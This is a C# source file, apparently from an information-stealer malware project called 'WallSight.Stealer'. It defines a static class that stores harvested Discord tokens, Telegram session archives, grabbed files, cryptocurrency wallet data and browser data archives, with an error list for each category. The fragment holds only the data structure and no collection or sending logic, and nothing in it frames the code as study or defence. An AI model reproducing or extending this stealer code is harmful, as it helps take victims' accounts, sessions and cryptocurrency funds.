namespace WallSight.Stealer.Core
{
    public static class Collector
    {
        public static List<string> DiscordTokens { get; set; } = [];
        public static List<string> DiscordErrors { get; set; } = [];
        public static byte[] TelegramSessionArchive { get; set; } = [];
        public static List<string> TelegramErrors { get; set; } = [];
        public static byte[] GrabbedFilesArchive { get; set; } = [];
        public static int GrabbedFilesCount { get; set; }
        public static List<string> GrabbedFilesErrors { get; set; } = [];
        public static Dictionary<string, byte[]> CryptoWallets { get; set; } = [];
        public static Dictionary<string, string> WalletsErrors { get; set; } = [];
        public static byte[] GrabbedBrowsersArchive { get; set; } = [];
        public static string BrowserError { get; set; } = string.Empty;
    }
}
